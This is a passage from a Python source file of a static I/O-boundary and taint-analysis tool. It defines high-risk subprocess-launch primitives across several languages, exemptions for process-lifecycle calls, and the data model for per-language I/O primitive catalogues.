    "os.cmd", "erlang.open_port",
    # Haskell (System.Process — `process` package)
    "System.Process.callCommand", "System.Process.callProcess",
    "System.Process.createProcess", "System.Process.rawSystem",
    "System.Process.readCreateProcess",
    "System.Process.readCreateProcessWithExitCode",
    "System.Process.readProcess",
    "System.Process.readProcessWithExitCode",
    "System.Process.spawnCommand", "System.Process.spawnProcess",
    "System.Process.system",
    "System.Process.Typed.readProcess", "System.Process.Typed.runProcess",
    "System.Process.Typed.startProcess",
    "System.Process.Typed.withProcessTerm",
    "System.Process.Typed.withProcessWait",
    # Haskell (System.Process.Text — `process-extras`, community overlay).
    # The Text-typed twins of the process readers above; same launch, so the
    # same high-risk classification (WI-zozun).
    "System.Process.Text.readCreateProcess",
    "System.Process.Text.readCreateProcessWithExitCode",
    "System.Process.Text.readProcess",
    "System.Process.Text.readProcessWithExitCode",
    # Swift (Foundation.Process). The calls that start the child (INV-vamif),
    # not the ``launchPath`` property, which no call edge can reach.
    "Process.run", "Process.launch", "Process.launchedProcess",
    # Objective-C (Foundation NSTask), including the class-method launchers.
    "NSTask.launch", "NSTask.launchAndReturnError:",
    "NSTask.launchedTaskWithLaunchPath:arguments:",
    "NSTask.launchedTaskWithExecutableURL:arguments:error:terminationHandler:",
})


HIGH_RISK_EXEMPTIONS_SUBPROCESS: frozenset[str] = frozenset({
    # These qualified names appear in io_primitives YAML catalogs with
    # boundary=subprocess (so taint analysis tracks them) but are
    # intentionally NOT high-risk for display purposes: they operate on
    # an already-launched process (signal, wait, cleanup). (Ending the
    # CURRENT process and a PATH lookup are not rowed subprocess at all;
    # INV-mulul, INV-dukam.) The drift guard
    # (Tests::TestHighRiskPrimitivesDriftGuard, WI-sugav) requires every
    # boundary=subprocess catalog entry to land in either
    # HIGH_RISK_PRIMITIVES or this set.
    #
    # Python subprocess.Popen (WI-jabus). Lifecycle and I/O on an
    # ALREADY-LAUNCHED child; the launch itself is the CONSTRUCTOR, which
    # sits in HIGH_RISK_PRIMITIVES as "subprocess.Popen". Listing these as
    # high-risk would surface the same launch twice in the audit view and
    # would say `p.wait()` is arbitrary code execution, which it is not.
    # They carry boundary=subprocess so the taint walk still follows them,
    # which is the exact split this set exists to express -- and the same
    # shape as the Haskell entries below.
    "subprocess.Popen.communicate", "subprocess.Popen.wait",
    "subprocess.Popen.poll", "subprocess.Popen.terminate",
    "subprocess.Popen.kill", "subprocess.Popen.send_signal",
    # Go os/exec.LookPath / execabs.LookPath: not here; they are fs_read (a
    # PATH search that stats candidates and launches nothing; INV-dukam).
    # C / C++ — wait on an already-launched child (does not spawn).
    "sys/wait.wait", "sys/wait.waitpid",
    # Rust std::process.exit / abort and Elixir System.halt: not here.
    # Ending this process launches nothing, so they are not rowed subprocess
    # and there is nothing to exempt (INV-mulul).
    # Swift Foundation.Process / Objective-C NSTask: none. Their signal
    # members are ipc_send and waitUntilExit is not rowed (INV-babiz), so
    # they have no boundary=subprocess entries to exempt.
    # Haskell System.Process — signal / wait / cleanup on existing process.
    "System.Process.cleanupProcess",
    "System.Process.interruptProcessGroupOf",
    "System.Process.terminateProcess",
    "System.Process.waitForProcess",
    "System.Process.Typed.stopProcess",
})


def is_high_risk(primitive_name: str) -> bool:
    """Whether a primitive gets the subprocess ``high_risk`` display marker.

    This is a DISPLAY-ONLY triage flag scoped to ``subprocess`` — launching
    an external program (Popen, exec*, NSTask launch, JVM ProcessBuilder,
    BEAM Port spawning, Haskell System.Process spawn family, …) in every
    catalogue language, the one boundary with a clean "always risky"
    invariant. It is NOT a net/fs risk taxonomy: destructive-filesystem and
    network-egress risk are carried by the taint source/sink model
    (``AUTO_SINK_ZONE_MAP`` in ``taint.py``; ADR-0017 §2b) and, for network,
    the chain ``dst_tier`` — see the ``HIGH_RISK_PRIMITIVES`` module comment.
    """
    return primitive_name in HIGH_RISK_PRIMITIVES


def gate_named_entry(hits, name, module_hint, ambiguous_names,
                     *, call_construct=None):
    """Kind-aware no-module-context fallback (io-boundary:F3, INV-tapat/INV-maluk).

    The single shared decision for the *no usable module hint* case across all
    three catalog consumers — :meth:`IoBoundaryCatalog.lookup_with_module`
    (io-boundaries) and taint.py's ``_lookup_named_entry`` (taint match + the
    production propagation path). Duck-typed over ``IoPrimitive`` /
    ``TaintSink`` / ``TaintSource``: each ``hit`` exposes ``.module`` /
    ``.name`` / ``.kind``.

    This is reached only when there is no usable module hint (``module_hint``
    is ``None`` or ``"external"``); callers handle the qualified-name and
    module-filter branches *before* delegating here. With no receiver/module
    evidence:

    * an untyped *method* call (``call_construct == "method"``) cannot be
      verified against the catalogued receiver type, so it never matches —
      otherwise a call would match with no receiver verification (INV-tapat),
      and ``str.replace`` would match ``pathlib.Path.replace`` (INV-maluk);
    * a free-function call may still match, but only a *function*-kind hit —
      a method-kind primitive needs a module hint it does not have here, so
      method-kind hits are filtered out;
    * the ``ambiguous_names`` short-name set is retained as the meta-absent /
      non-Python safety net (the gate is additive — it does not replace it);
    * among the survivors a VOUCHED row is preferred to an UNVOUCHED one.
      Default overlays merge in FRONT of the base catalogue, so without this
      sort a bare ``readProcess`` after ``import System.Process`` would be
      attributed to ``System.Process.Typed`` — a ``provenance: community``
      row for a Hackage package the program never imported — and, because
      that row does not carry the boot library's ``simultaneous`` marker,
      the ``subprocess`` half of the crossing would vanish with it. ADR-0047
      lets an unvouched row ADD a detection; it does not let one REPLACE a
      vouched detection with a wrong module. Many (overlay, base) pairs
      share a short name across modules.
      A sort rather than a filter, so a row nobody else has still fires,
      and stable, so the first-declared abstention (INV-fatok) is unchanged
      among vouched rows. Hits from duck-typed callers that carry no
      ``unvouched`` attribute sort as vouched.
    """
    if call_construct == "method":
        return None
    non_method = [h for h in hits if not reached_through_an_instance(h.kind)]
    if call_construct == "constructor":
        # A construction names a TYPE and calls it. A row that is read, not
        # called, is not what it reaches: ``new URL(s)`` is no read of
        # ``document.URL``, though the two share the short name.
        non_method = [h for h in non_method if not read_not_called(h.kind)]
    if not non_method:
        return None
    if ambiguous_names and name in ambiguous_names:
        return None
    non_method.sort(key=lambda h: bool(getattr(h, "unvouched", False)))
    return non_method[0]


# ---------------------------------------------------------------------------
# Data model
# ---------------------------------------------------------------------------

BOUNDARY_RULING_UNDECIDABLE: Final[str] = "call_site_undecidable"
BOUNDARY_RULING_UNRULED: Final[str] = "unruled"

VALID_BOUNDARY_RULINGS: Final[frozenset[str]] = frozenset({
    BOUNDARY_RULING_UNDECIDABLE,
    BOUNDARY_RULING_UNRULED,
})

MULTI_BOUNDARY_REASON_MODE: Final[str] = "mode"
MULTI_BOUNDARY_REASON_SIMULTANEOUS: Final[str] = "simultaneous"


@dataclass(frozen=True)
class IoPrimitive:
    """A single I/O primitive function or method.

    Attributes:
        boundary: The I/O boundary classification (e.g. "fs_read", "net_send").
        module: The module or class path (e.g. "os", "pathlib.Path").
        name: The function or method name (e.g. "listdir", "read_text").
        kind: How the primitive is reached from ``module`` -- the
            io-primitive-kind axis (ADR-0059): ``method`` iff called on an
            INSTANCE of ``module``; ``function`` iff called on ``module`` itself
            (namespace, package, type, companion object, named global) or with
            no owner; ``attribute`` iff read, not called. A property of the
            primitive, never of what an analyzer stamps.
        notes: Optional human-readable notes about classification caveats.
        simultaneous: The primitive genuinely crosses THIS boundary AT THE SAME
            TIME as its other declarations (INV-zumin). Default False, which is
            the safe reading for every other multi-boundary shape.

            A primitive can be declared under several boundaries for three
            different reasons, and only one of them is a defect:

            * DISAMBIGUATED AT MATCH TIME — ``builtins.open`` is fs_read or
              fs_write depending on ``io_mode``. Never both at once.
            * UNDECIDABLE AT THE CALL SITE — C's ``unistd.write`` is fs_write,
              net_send or ipc_send depending on the fd's type. EXACTLY ONE is
              true; which one is not knowable here.
            * SIMULTANEOUSLY TRUE — ``scala.sys.process.Process.apply`` both
              launches a program and (through it) writes files. Nothing to
              disambiguate; without the marker, row order silently discards
              one.

            THE FIRST TWO ARE INDISTINGUISHABLE FROM THE THIRD IN THE YAML —
            all three look like "several rows, no mode" — which is why this is
            a declared marker rather than something inferred. Inferring it
            would multiply the undecidable rows and manufacture a ``net_send``
            chain for every C write to stdout: a false violation, which is the
            expensive direction.

            It is a property of the PRIMITIVE, but the rows carrying it live in
            different YAML sections by construction (one per boundary), so
            :meth:`IoBoundaryCatalog.simultaneous_boundaries_for` refuses a
            primitive whose rows disagree rather than picking one — a marker
            that is live or inert depending on which section a later editor
            updated would be the row-order hazard again, wearing a new hat.
    """

    boundary: str  # axis: io-boundary
    module: str  # axis: module-key
    name: str  # axis: free-text — the primitive's own function/method name, used WHOLE as a dict key (``_by_short[p.name]``) and never decomposed; the module qualifier lives in the sibling slot.
    kind: str  # axis: io-primitive-kind
    notes: str = ""  # axis: free-text — prose caveats for a human reader; no consumer branches on it.
    simultaneous: bool = False
    #: True when this row came from a COMMUNITY overlay — a file declaring
    #: ``provenance: community``, wherever it sits (ADR-0061 ruling 3): rows
    #: hypergumbo distributes and discloses but does NOT vouch for
    #: (ADR-0047). It is deliberately asymmetric in effect: an unvouched row
    #: can still produce a DETECTION (that direction only ever adds findings)
    #: but must never license a CLEAN verdict, because "the catalogue
    #: classified this call" means "examined" (INV-buzab), and the presence of
    #: SOME rows must not vouch for the rest (INV-zubuh).
    #: Without this an unvouched ``requests.post`` row would silently turn a
    #: withheld ``fs_write`` verdict into ``confirmed`` for every repo that
    #: uses requests — the false-all-clear direction, shipped by default.
    unvouched: bool = False
    abstains_to: Optional[str] = None  # axis: io-boundary
    """Which row an UNSTAMPED call falls back to, for this primitive (INV-fatok).

    ``_narrow_by_target_kind`` returns the candidate list untouched when no
    ``io_target_kind`` resolves, and whatever selects afterwards takes the
    FIRST row. Before this field, which row that was came from the order of
    :data:`CATALOG_BOUNDARY_TYPES` -- a frozen module-level list, identical for
    every language -- so ``c.yaml``'s note "THIS ROW STAYS FIRST" described a
    property it did not control. Moving a whole boundary block in the YAML,
    with the parsed content asserted byte-identical, does not move the loaded
    indices.

    WHICH FALLBACK IS CONSERVATIVE IS A PROPERTY OF THE PRIMITIVE, WHICH IS WHY
    ONE GLOBAL ORDER CANNOT SERVE. c's ``fgets`` was fs_read-ONLY, a false
    NEGATIVE (fs_read mints no taint source, so a read of stdin minted
    nothing): its conservative direction is toward not minting, and the
    registry order already gives it that. go's ``bufio.NewScanner`` is
    ipc_recv-ONLY, a false POSITIVE (a source minted over every file read): its
    conservative direction is the opposite one. Measured, adding go's fs_read
    row moves 51 rows over six repositories -- 46 correctly, and 5 wrongly,
    every one of the five with ``io_target_kind`` ABSENT, i.e. moved by the
    fallback flipping rather than by anything inferred, each losing a TRUE
    untrusted_input source.

    ``None`` LEAVES THE REGISTRY ORDER ALONE, so this is forward-only: every
    row shipped before this field behaves exactly as it did.

    DECLARED, NOT INFERRED, and validated at load because all three failure
    modes are silent -- a misspelled boundary, a boundary the primitive has no
    row for, and two rows of one primitive naming different targets would each
    leave the catalogue READING as though a fallback had been chosen while the
    registry order quietly decided it. That is the very defect this removes.
    """
    requires_target_kind: Optional[str] = None  # axis: bounded-enum
    """The ``io_target_kind`` without which this row does NOT apply (WI-dorus).

    One of the target kinds :data:`_READ_TARGET_KIND_BOUNDARY` /
    :data:`_WRITE_TARGET_KIND_BOUNDARY` key -- ``host_path``, ``std_stream``,
    ``pipe``, ``net_stream`` -- and it must map to THIS row's boundary in this
    row's direction (checked at load). ``_narrow_by_target_kind`` keeps the row
    only when every collapsed site's stamp resolves to it. There is NO
    abstention: an unstamped call does not fall back to the row, it stays
    unclassified, which is what it was before the row existed -- the WI-suhug
    rule ("an unrecoverable origin classifies exactly as before") for a type
    whose unstamped population has no safe default. ``java.io.PrintStream`` is
    the case: ``System.out.println`` is a standard-output write, but a
    PrintStream is also a buffer, a file or a socket, and classifying those as
    a log would stop them withholding a verdict they cannot support.
    """
    requires_argument_count: Optional[tuple[int, ...]] = None
    """The numbers of arguments a call may write for this row to apply.

    For a primitive whose crossing depends on HOW MANY arguments it is
    given, which no receiver, mode or stream decides. JavaScript's ``new
    Date()`` samples the host clock; ``new Date(ms)`` builds a value from
    what it is handed; ``new Date(y, m, d)`` reads its fields in the host's
    time zone. A row states one count (``0``) or several (``[0, 2, 3]``).
    It holds when SOME collapsed call site states one of them
    (:func:`call_site_argument_counts`): one construction that reads the
    clock is a clock read, whatever the function's other constructions do. A
    site that states no count (a spread argument, an analyzer that does not
    count) is none of them, so the row is dropped without a stated match:
    there is no fallback, as for ``requires_target_kind``.

    Taint derives no source from such a row (``taint.derive_sources``): its
    matcher reads no argument count, and a source that fired on every
    ``new Date(x)`` would be wrong more often than right.
    """

    resource_naming_args: Optional[list[int]] = None
    """Argument positions that merely NAME the resource this sink acts on
    (WI-bulag / arc T9, owner ruling 2026-09-13 option (i)).

    The caddy-config-to-``os.Chmod`` shape: a content-shaped value reaches the
    sink, but all it does is SELECT which resource the sink acts on. ``None``
    means nobody classified this row, which is every row outside the
    observed-reached head and is not a claim about the row.
    """
    resource_is_danger: bool = False
    """Whether NAMING the resource is itself the finding (the second ruled bit).

    ``True`` for the path-traversal sinks that sit inside the reached head --
    ``unistd.unlink``, ``stdio.fopen``, ``stdio.fclose`` -- where a tainted
    path argument IS the vulnerability rather than noise around it. The owner's
    ruling is explicit that this bit is not optional and must not be simplified
    away: a one-bit annotation would mark those rows "merely selects" and
    SUPPRESS TRUE FINDINGS, the false-all-clear direction.
    """
    content_args: Optional[list[int]] = None
    """Argument positions that carry CONTENT -- the SOUNDNESS GUARD (T9).

    The walk carries NO argument identity (no ``arg_index`` field exists, and
    ``TaintFlowFinding`` records only the sink primitive/module/symbol), so a
    finding at a MIXED sink -- one that names a resource AND takes content,
    like ``fprintf(stream, fmt, ...)`` -- cannot be attributed to an argument.
    Suppressing it on the strength of the two ruled bits would kill a finding
    whose tainted value reached ``fmt``. Measured over the top-20 reached head,
    mixed sinks are 58.0% of mentions against 7.1% soundly suppressible.

    **``None`` and ``[]`` are DIFFERENT and the difference is the point.**
    ``None`` is CANNOT DETERMINE -- nobody classified the row -- and never
    licenses suppression. ``[]`` is DECLARED to take no content argument and is
    the only value that does.
    """
    boundary_ruling: Optional[str] = None  # axis: bounded-enum
    """Why this primitive is catalogued under several boundaries (INV-vaduk).

    ``None`` for a single-boundary primitive, and for the two shapes whose
    reason is already recoverable from elsewhere — mode-discrimination (read
    from the mode-argument table) and :attr:`simultaneous`. Ask
    :func:`multi_boundary_reason`, which is the one predicate that consults
    all three; this attribute alone answers only part of the question.

    The two values it does carry:

    * ``call_site_undecidable`` — EXACTLY ONE boundary is true and the call
      site cannot know which, because the answer was established elsewhere.
      C's ``unistd.write`` is fs_write, ipc_send or net_send depending on
      what the fd IS; haskell's ``hPutStrLn`` is fs_write or logging
      depending on which Handle it is given, which its own ``logging`` row
      already says in prose ("stderr handle used for logging").
    * ``unruled`` — an open question, deliberately visible rather than
      absent. Following the ``write_discipline: unaudited`` precedent: debt a
      gate counts beats debt that absence hides.

    BEFORE THIS FIELD, ABSENCE MEANT BOTH. A census of the 15 shipped
    catalogues found 29 multi-boundary primitives, 17 declaring a
    discriminator and 12 declaring nothing — and no consumer or reviewer
    could tell C's deliberately-undecidable ``unistd.write`` from haskell's
    ``newTVar``, which is declared ``[db_read, db_write]`` and is neither."""
    returns_handle: bool = False
    """The call crosses this boundary AT THE CALL but returns a HANDLE, not the
    data it read (ADR-0049 Ruling 4, the Handle-constructor shape) -- WI-patit.

    ``urllib.request.build_opener()`` is the case. It reads the ``*_proxy``
    environment variables (its default ``ProxyHandler`` calls ``getproxies()``),
    so it is rowed ``env_read`` and the read is classified here, at the call:
    ``io-boundaries`` and a ``must_not_exist: env_read`` claim still see it. But
    what it hands its caller is an ``OpenerDirector``, and the owner ruled
    (2026-10-04) that a handle constructor's own configuration read is not data
    sent through the handle: OPENER SENDS STAY CLEAN, as ``urlopen(url)`` --
    which performs the same proxy read -- always was. Before this field the
    auto-derived ``host_secret`` source tainted the returned opener, and since
    taint models a sink's RECEIVER as a carrier, every ``opener.open(url)`` was
    a ``host_secret -> network`` flow with no secret in any argument.

    CONSEQUENCE, IN ONE PLACE. ``taint._derive_auto_imports_from_io_primitives``
    derives this row's ``TaintSource`` with ``return_tainted=False``, and
    ``taint.find_source_callers`` mints nothing for a source that taints neither
    its return value nor an argument. The boundary itself is untouched.

    NOT the deferred-crossing shapes ADR-0049 discloses through ``net_listen``
    / ``db_compose``: there the crossing has NOT happened yet (the data arrives
    later, at a read of the handle). Here it HAS happened and its content stays
    inside the handle. A receive handle (``bufio.NewReader``, ``sys.stdin``)
    keeps minting until the separate handle-constructor ruling ADR-0049 leaves
    open is taken; nothing marks it.

    Inbound boundaries only, refused at load elsewhere: the field qualifies what
    a READ hands back, and on a write-direction row it would derive nothing
    while reading as a ruling.
    """

    @property
    def qualified_name(self) -> str:
        """Full dotted name: module.name."""
        return f"{self.module}.{self.name}"


#: The keys :meth:`IoBoundaryCatalog._from_dict` and its callers read, at
#: each level. Anything else is refused by name (WI-hapon). ``provenance`` and
#: ``retrieved`` are read before the load (the ADR-0061 tier, the
#: ``DefaultOverlay`` disclosure); ``stdlib_provenance`` is validated by
#: ``_validate_catalog_dict``. ``seeded_from`` (the version ``init-catalogs``
#: stamps on a seeded copy, documented in that directory's README) and a
#: completeness entry's ``source_url`` / ``notes`` are read by PEOPLE judging
#: staleness and provenance, and are accepted for that.
_CATALOGUE_KEYS: Final[frozenset[str]] = frozenset(CATALOG_BOUNDARY_TYPES) | {
    "language", "status", "provenance", "retrieved", "stdlib_provenance",
    "stdlib_modules", "stdlib_prefixes", "stdlib_other", "ambiguous_names",
    "module_completeness", "stdlib_module_completeness", "seeded_from",
}
_ROW_KEYS: Final[frozenset[str]] = frozenset(YAML_SECTIONS) | {
    "module", "notes", "simultaneous", "boundary_ruling", "abstains_to",
    "requires_target_kind", "requires_argument_count", "resource_naming",
    "returns_handle",
}
_STDLIB_OTHER_ROW_KEYS: Final[frozenset[str]] = frozenset(YAML_SECTIONS) | {
    "module", "notes",
}
_COMPLETENESS_ROW_KEYS: Final[frozenset[str]] = frozenset({
    "module", "completeness", "retrieved", "notes", "source_url", "types_read",
})
#: Where a near-miss key's meaning lives, said beside the refusal.
_UNREAD_KEY_REASONS: Final[dict[str, str]] = {
    "fs_delete": (
        " There is no fs_delete boundary: removing a file is fs_write, as "
        "os.remove and shutil.rmtree are in the shipped catalogues."
    ),
}


@dataclass
class IoBoundaryCatalog:
    """Loaded I/O primitive catalog for a single language.

    Provides O(1) lookup by qualified name and O(1) lookup by short name
    (unqualified). Short-name lookup may return multiple matches (e.g.
    ``open`` is both fs_read and fs_write).

    ``status`` is a bounded enum of exactly three values, and the third is
    not declarable:

    * ``provenance_declared`` — the catalogue cites its stdlib source, which
      is validated at load against the provenance allowlist.
    * ``in_progress`` — the catalogue is partial; absence of a row is not
      evidence the primitive is absent.
    * ``unsupported`` — the status of a catalogue that DOES NOT EXIST
      (:data:`CATALOG_STATUS_UNSUPPORTED`, WI-gofah). A YAML may not declare
      it — ``_validate_catalog_dict`` refuses it — because it describes the
      absence of the file rather than anything the file says. Set only on
      ``load_catalog``'s missing-file fallback.
    """

    language: str  # axis: language
    primitives: list[IoPrimitive] = field(default_factory=list)
    ambiguous_names: frozenset[str] = field(default_factory=frozenset)
    # True when a YAML catalog (or alias/parent) was loaded for this
    # language. False when no catalog exists — this is the signal callers
    # (io-boundaries, taint-flow) use to distinguish "found zero I/O" from
    # "language unsupported". A silent zero is output identical to a clean
    # codebase, plus false security confidence in taint-flow (INV-javam).
    is_supported: bool = True
    # True when this language ships NO catalogue and every row came from a
    # project-local overlay (WI-guhuv). Such a catalogue classifies (is_supported)
    # but declares no stdlib, cites no provenance and dates no module the user
    # did not date, so it must never read as a curated catalogue; the CLI says
    # so on stderr (``commands.io_catalogs._warn_overlay_only_catalogs``).
    overlay_only: bool = False
    # Catalog status, named for what is CHECKED (INV-titih).
    # ``"provenance_declared"`` means the catalog cites its stdlib source
    # (``stdlib_provenance.source_url``: https, allowlisted documentation
    # host — validated at load time) — a citation check, NOT a coverage
    # claim. Coverage is claimed per-module via ``module_completeness``
    # (dated audits, per-slot and exact). The retired value ``"complete"``
    # is refused at load: it read as coverage while checking only the
    # citation. ``"in_progress"`` means the catalog is partial;
    # downstream code flags ``external_potential`` reports as
    # unreliable for in-progress languages so absence-of-catalog-hit
    # isn't conflated with "definitely third-party".
    #
    # THREE VALUES, AND THE THIRD IS NOT DECLARABLE BY A FILE.
    # ``provenance_declared`` and ``in_progress`` are what a catalogue YAML may
    # say about itself, and ``_validate_catalog_dict`` refuses anything else.
    # :data:`CATALOG_STATUS_UNSUPPORTED` describes the ABSENCE of a catalogue
    # and is set only on ``load_catalog``'s missing-file fallback, where a
    # file's self-description cannot exist (WI-gofah).
    #
    # WHY THAT THIRD VALUE RATHER THAN THE DEFAULT. Left at the default, a
    # catalogue that does not exist would answer "provenance_declared". The
    # current readers ask ``== "in_progress"`` and would not notice, but that
    # is a property of those call sites, not of the field: a consumer asking
    # ``== "provenance_declared"`` would get a citation-backed answer for a
    # language nobody catalogued, and it would fail OPEN.
    status: str = "provenance_declared"  # axis: bounded-enum
    # Provenance of the stdlib symbol list. ``None`` for
    # ``status: in_progress``; required (and validated) for
    # ``status: provenance_declared``. Shape: ``{source_url, version,
    # retrieved, notes?}``.
    stdlib_provenance: Optional[dict[str, Any]] = None
    # Stdlib qualified names that are NOT I/O primitives
    # (e.g., ``math.sqrt``). Used by the ``external_potential``
    # filter to drop "first-party calls a stdlib non-IO symbol" from
    # the bucket — those aren't catalog gaps. Empty when a catalogue
    # has no ``stdlib_other:`` section.
    stdlib_other: frozenset[str] = field(default_factory=frozenset)
    # Enumerated stdlib module names for this language. Populated
    # from the authoritative interpreter list (for Python, the union of
    # ``sys.stdlib_module_names`` over every supported interpreter, WI-gisan;
    # equivalent authoritative sources for other languages). Used as input to
    # :meth:`is_stdlib_module`, which answers RECOGNITION only.
    stdlib_modules: frozenset[str] = field(default_factory=frozenset)
    # Stdlib module name prefixes — useful for languages where
    # stdlib modules live under a hierarchical namespace (e.g. Go's
    # ``encoding/`` family, Java's ``java.*``, Rust's ``std::*``).
    # Membership in :meth:`is_stdlib_module` matches if any prefix is
    # a strict prefix of the queried module (with the module name's
    # separator between prefix and remainder).
    stdlib_prefixes: tuple[str, ...] = field(default_factory=tuple)
    # Per-module exhaustiveness flag. Module names appearing
    # here are treated as closed-world — i.e., we've audited the
    # module and any unmatched call into it is provably NOT an I/O
    # primitive (so the F3 Filter 2 ``external_potential`` skip is
    # safe for them). The long tail of modules stays unflagged;
    # Filter 2 does not fire for them. Each entry's value carries the
    # ``retrieved:`` date for provenance, paralleling the
    # catalog-level ``stdlib_provenance.retrieved`` field.
    #
    # NOT ``stdlib_``-PREFIXED, because the concept is not stdlib-specific.
    # Overlays are where third-party surface goes, and an overlay may
    # declare ``numpy`` or ``tree_sitter`` enumerated, so a field named
    # ``stdlib_*`` would hold two populations under a name that describes
    # one — the conceptual leak the fundamental-concept audit exists to
    # catch. Who may write the key is a separate question from what it
    # means. The legacy YAML spelling ``stdlib_module_completeness`` is
    # still read from SHIPPED catalogues (see ``_from_dict``).
    module_completeness: dict[str, str] = field(
        default_factory=dict,
    )
    # The grants whose author also read the TYPES the module defines, with
    # the date (a grant row's ``types_read:``). Only such a grant vouches for
    # a slot naming one of its types (ADR-0016 §7: every grant made before
    # that ruling is re-read once against the wider bar; until it is, it
    # vouches for the module's own name alone, as it did when it was made).
    module_types_read: dict[str, str] = field(
        default_factory=dict,
    )
    # THE THREE INDICES BELOW ARE DERIVED FROM ``primitives``, BUILT BY THE
    # FIRST LOOKUP (:meth:`_ensure_indices`), AND THIS OBJECT'S OWN.
    #
    # Built lazily because most catalogues are never read: ``load_catalog``
    # constructs several on the way to the one it returns (the shipped file,
    # each overlay, a ``dataclasses.replace`` per restored field), and
    # indexing in ``__post_init__`` would index a large catalogue once per
    # intermediate object on every load.
    #
    # Its own because ``dataclasses.replace`` passes every init field of the
    # old object to the new one, these dictionaries included: building in
    # place would then rebuild the ORIGINAL's index from the copy's rows
    # (``replace(c, primitives=[])`` would leave ``c.lookup`` finding nothing).
    # ``__post_init__`` therefore gives each object fresh dictionaries.
    #
    # ``compare=False``: they say nothing ``primitives`` does not, and with
    # them compared a catalogue that has been read would differ from an
    # equal one that has not.
    _by_qualified: dict[str, IoPrimitive] = field(
        default_factory=dict, repr=False, compare=False,
    )
    # Every row for a qualified name, not just the first. ``_by_qualified``
    # keeps one row per name and that is correct for the single-boundary
    # majority, but a DUAL-CLASSIFIED primitive (``builtins.open`` is
    # ``fs_read`` with its default mode and ``fs_write`` when handed ``"w"``)
    # would lose its second row there, so ``open(p, "w")`` would resolve to
    # ``fs_read`` and a real write would be invisible. Mode
    # discrimination cannot recover a row the index never kept, so this
    # index keeps both and lets :func:`select_by_mode` choose.
    _by_qualified_all: dict[str, list[IoPrimitive]] = field(
        default_factory=dict, repr=False, compare=False,
    )
    _by_short: dict[str, list[IoPrimitive]] = field(
        default_factory=dict, repr=False, compare=False,
    )
    # Not an init field, so ``dataclasses.replace`` cannot carry it over: a
    # new object always starts with nothing built.
    _indices_built: bool = field(
        default=False, init=False, repr=False, compare=False,
    )

    def __post_init__(self) -> None:
        """Give this object its own, empty, not-yet-built indices."""
        self._by_qualified = {}
        self._by_qualified_all = {}
        self._by_short = {}
        self._indices_built = False

    def _ensure_indices(self) -> None:
        """Build the indices if nothing has yet. Every reader calls this."""
        if not self._indices_built:
            self._rebuild_indices()

    def _rebuild_indices(self) -> None:
        """Rebuild the qualified-name and short-name lookup dicts.

        Run by the first lookup. A caller that edits ``primitives`` in place
        AFTER a lookup must call it again; nothing in the tree does.
        """
        self._indices_built = True
        self._by_qualified.clear()
        self._by_qualified_all.clear()
        self._by_short.clear()
        for p in self.primitives:
            # Qualified name: first one wins for the single-row index.
            # Duplicates are NOT a data error — see ``_by_qualified_all``.
            if p.qualified_name not in self._by_qualified:
                self._by_qualified[p.qualified_name] = p
            self._by_qualified_all.setdefault(p.qualified_name, []).append(p)
            # SEPARATOR-INSENSITIVE ALIAS (WI-vipur, INV-rilit).
            # A caller may spell one primitive three ways and mean the same
            # row. ``qualified_name`` joins with a DOT unconditionally, so a
            # ``::`` module yields the MIXED ``std::env.consts``; the producer
            # emits the language's own ``std::env::consts``; and a fully
            # dotted ``std.env.consts`` is the third.
            #
            # A DOT-ONLY ALIAS IS NOT ENOUGH: ``qualified_name.replace("::",
            # ".")`` covers the mixed and dotted forms and MISSES the
            # fully-colon one, so
            # ``rust:std::env:0-0:std::env::consts:attribute`` would classify
            # as NOTHING while the dotted twin matched ``env_read``.
            #
            # Folding through the one shared normaliser covers all three by
            # construction rather than by enumerating spellings.
            folded = normalize_module_separators(p.qualified_name)
            if folded != p.qualified_name:
                self._by_qualified.setdefault(folded, p)
                # The alias goes in BOTH indices or the lookups disagree:
                # with it in only the single-row index, every Rust/C++ `::`
                # primitive silently stops matching (`test_rust.py` pins
                # this on `std::env.consts`).
                self._by_qualified_all.setdefault(folded, []).append(p)
            # Short name: may have multiple (e.g. open → fs_read + fs_write)
            self._by_short.setdefault(p.name, []).append(p)

    def _qualified_rows(self, name: str) -> list[IoPrimitive]:
        """Every row indexed under ``name``, SPELLING-INSENSITIVELY.

        ONE HOME FOR THE FOLD (LIVE.md rule 7). Three methods ask the
        qualified index the same question — :meth:`lookup`,
        :meth:`lookup_all` and :meth:`lookup_with_module` — and folding in
        only some of them lets ``lookup`` match ``std::env::consts`` while
        ``classify_call``, which routes through ``lookup_with_module``,
        returns ``None``. The raw spelling is tried first so an exact hit
        costs nothing.
        """
        self._ensure_indices()
        hits = self._by_qualified_all.get(name)
        if hits:
            return list(hits)
        return list(self._by_qualified_all.get(
            normalize_module_separators(name), []))

    def _short_rows(self, name: str) -> list[IoPrimitive]:
        """Every row whose own (unqualified) name is ``name``; a fresh list."""
        self._ensure_indices()
        return list(self._by_short.get(name, []))

    def lookup(self, name: str) -> Optional[IoPrimitive]:
        """Look up a primitive by qualified or short name.

        Returns the first match, or None if not found. For names that
        map to multiple boundaries (like ``open``), use ``lookup_all()``.
        """
        rows = self._qualified_rows(name)
        if rows:
            return rows[0]
        hits = self._short_rows(name)
        return hits[0] if hits else None

    def lookup_all(self, name: str) -> list[IoPrimitive]:
        """Look up all primitives matching a qualified or short name.

        Returns all matches (may be empty). Useful for names like ``open``
        that are classified under multiple boundary types.
        """
        # A qualified name can still carry several rows — ``builtins.open``
        # is both ``fs_read`` and ``fs_write``. Returning only the first
        # would hide the write row from every caller.
        rows = self._qualified_rows(name)
        if rows:
            return rows
        return self._short_rows(name)

    def all_boundaries_for(self, qualified_name: str) -> set[str]:
        """Every boundary this catalogue declares for one primitive.

        The plain question ``lookup_with_module`` cannot answer, because it
        returns a single :class:`IoPrimitive` and a multi-boundary primitive
        therefore loses all but one declaration to YAML row order (INV-zumin).
        ``scala.sys.process.Process.apply``, for example, is declared
        ``[fs_write, subprocess]``; through ``lookup_with_module`` alone it
        tags ``fs_write`` and the launch is undetectable as a subprocess.

        Returns the empty set for a name the catalogue does not carry —
        "asked, nothing declared", which is distinct from ``lookup``'s ``None``
        ("no match") and from a caller that never asked.
        """
        return {
            p.boundary for p in self.primitives
            if p.qualified_name == qualified_name
        }

    def simultaneous_boundaries_for(self, qualified_name: str) -> set[str]:
        """The boundaries a primitive crosses AT THE SAME TIME, or empty.

        The narrow question, and the only one that licenses tagging an edge
        with more than one boundary. Empty for a single-boundary primitive, and
        empty for the two multi-boundary shapes that are NOT simultaneous —
        mode-disambiguated (``builtins.open``) and call-site-undecidable
        (``unistd.write``) — because for those exactly one boundary is true per
        call and reporting both would assert something the analysis never
        established.

